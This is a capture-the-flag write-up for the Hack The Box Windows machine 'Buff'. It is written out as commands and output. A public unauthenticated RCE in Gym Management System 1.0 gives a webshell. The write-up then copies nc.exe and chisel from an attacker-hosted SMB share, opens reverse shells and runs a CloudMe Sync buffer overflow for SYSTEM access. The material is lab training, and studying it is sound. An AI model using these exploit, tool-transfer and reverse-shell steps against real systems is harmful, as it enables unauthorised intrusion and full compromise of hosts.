---
title: "Buff - Writeup"
linkTitle: "Buff"
weight: 20
featured: true
platform: "HTB"
name: "Buff"
os: "Windows"
difficulty: "Easy"
points: 20
release: "18 Jul 2020"
ip: "10.129.2.18"
# Drop a real avatar at static/img/htb/buff.png and uncomment:
# avatar: "/img/htb/buff.png"
tags: ["windows", "gym-management-system", "unauthenticated-rce", "impacket-smbserver", "chisel-tunnel", "cloudme-buffer-overflow", "cve-2018-6892", "system-shell"]
description: "Easy Windows box running Gym Management System 1.0. An unauthenticated RCE in the web app gives a foothold, then a chisel tunnel reaches a loopback-only CloudMe Sync service whose known buffer overflow delivers a SYSTEM shell."
---

{{< htb name="Buff" os="Windows" difficulty="Easy" points="20" release="18 Jul 2020" ip="10.129.2.18" platform="HTB" >}}

## Reconnaissance

```
(root㉿kali)# rustscan -a 10.129.2.18 -- -sCV
```
```
Open 10.129.2.18:7680
Open 10.129.2.18:8080

PORT     STATE SERVICE    VERSION
7680/tcp open  pando-pub?
8080/tcp open  http       Apache httpd 2.4.43 (Win64) OpenSSL/1.1.1g PHP/7.4.6
|_http-title: mrb3n's Bro Hut
```

Only a web server on 8080 and an unidentified 7680. The page title is a personal joke rather than a product name, so the app itself needs a closer look.

![About Fitness home page with a sign-in form on port 8080](/img/htb/buff/01-about-fitness-homepage.png)

## Enumeration

The site is a gym-themed front end with a login form. The contact page gives away the actual software behind it.

![Contact page footer reading mrb3n's Bro Hut, Made using Gym Management Software 1.0](/img/htb/buff/02-contact-page-footer.png)

**Gym Management System 1.0**, a known vulnerable PHP application.

```
(root㉿kali)# searchsploit Gym Management
```
```
Gym Management System 1.0 - 'id' SQL Injection                         | php/webapps/48936.txt
Gym Management System 1.0 - Authentication Bypass                      | php/webapps/48940.txt
Gym Management System 1.0 - Unauthenticated Remote Code Execution      | php/webapps/48506.py
```

An unauthenticated RCE exists for this exact version, no login needed at all.

## Initial Foothold

```
(root㉿kali)# searchsploit -m php/webapps/48506.py
(root㉿kali)# python2.7 /root/48506.py 'http://10.129.2.18:8080/'
```
```
[+] Successfully connected to webshell.
C:\xampp\htdocs\gym\upload> dir
 Directory of C:\xampp\htdocs\gym\upload
17/10/2026  10:38                53 kamehameha.php
```

The exploit uploads a PHP webshell directly, landing execution under the web server's XAMPP path. From here, pulling in a proper binary is more useful than working through the webshell one command at a time.

```
(root㉿kali)# impacket-smbserver share . -smb2support
```
```
C:\xampp\htdocs\gym\upload> copy \\10.10.15.46\share\nc.exe C:\Users\shaun\Desktop\nc.exe
        1 file(s) copied.
```

```
(root㉿kali)# rlwrap nc -lnvp 443
```
```
listening on [any] 443 ...
connect to [10.10.15.46] from (UNKNOWN) [10.129.2.18] 49797
Microsoft Windows [Version 10.0.17134.1610]

C:\xampp\htdocs\gym\upload>cd ../../../
```

A reverse shell lands as the local user `shaun`.

## Privilege Escalation

```
C:\Users\shaun>netstat -ano | findstr TCP | findstr ":0"
```
```
TCP    127.0.0.1:8888         0.0.0.0:0              LISTENING       6268
```

Port 8888 is bound only to loopback, consistent with a `CloudMe Sync` installation, a known vulnerable service, but it's unreachable directly from outside the box. A pivot through `shaun`'s own shell solves that.

```
(root㉿kali)# impacket-smbserver share . -smb2support
```
```
C:\Users\shaun>copy \\10.10.15.46\share\chisel.exe .
C:\Users\shaun>.\chisel.exe client 10.10.15.46:4445 R:8888:localhost:8888
```

```
(root㉿kali)# ./chisel server --reverse --port 4445
```
```
2026/10/17 08:10:02 server: Reverse tunnelling enabled
2026/10/17 08:11:03 server: session#1: tun: proxy#R:8888=>localhost:8888: Listening
```

Chisel forwards the box's local-only port 8888 back to the attacking machine as if it were local there too. With the tunnel up, the known CloudMe Sync 1.11.2 buffer overflow (CVE-2018-6892) can target it directly.

```
(root㉿kali)# searchsploit cloudme
(root㉿kali)# searchsploit -m windows/remote/48389.py
```

The PoC needs a reverse shell payload generated for the listener, dropped into the script in place of its placeholder bytes.

![Buffer overflow PoC script with the generated shellcode payload inserted](/img/htb/buff/03-cloudme-bof-payload.png)

```
(root㉿kali)# python 48389.py
```

```
(root㉿kali)# rlwrap nc -lnvp 4411
```
```
listening on [any] 4411 ...
connect to [10.10.15.46] from (UNKNOWN) [10.129.2.18] 49808
Microsoft Windows [Version 10.0.17134.1610]

C:\Windows\system32>type C:\Users\shaun\Desktop\user.txt
f9054b6123fe1b9c2662844f16b9b048

C:\Windows\system32>type C:\Users\Administrator\Desktop\root.txt
c536b5c9a15996e19721030e0c2764c8
```

The CloudMe Sync service runs with SYSTEM privileges, so the buffer overflow shell lands at the top immediately, both flags are readable from the same session.

## Lessons learned

- A vague or joke-themed page title doesn't mean the app behind it is custom. Checking a static page like `contact.php` for a software credit line identified the exact vulnerable product, **Gym Management System 1.0**, without needing to log in or fuzz for it.
- An unauthenticated RCE that lands as a webshell is worth upgrading to a real reverse shell quickly. Dropping `nc.exe` over an Impacket SMB share and catching a listener gives a far more usable session than issuing commands one at a time through a web form.
- `netstat -ano` showing a port bound to `127.0.0.1` only, rather than `0.0.0.0`, is the signal to pivot rather than attack it directly. Chisel's reverse SOCKS/port forwarding makes a loopback-only service reachable from the attacking machine as if it were local.
- When a service is known-vulnerable but loopback-restricted (CloudMe Sync here), the privilege escalation path is really "reach the port", the exploit itself is a known PoC, the harder part is the tunnel to get there.
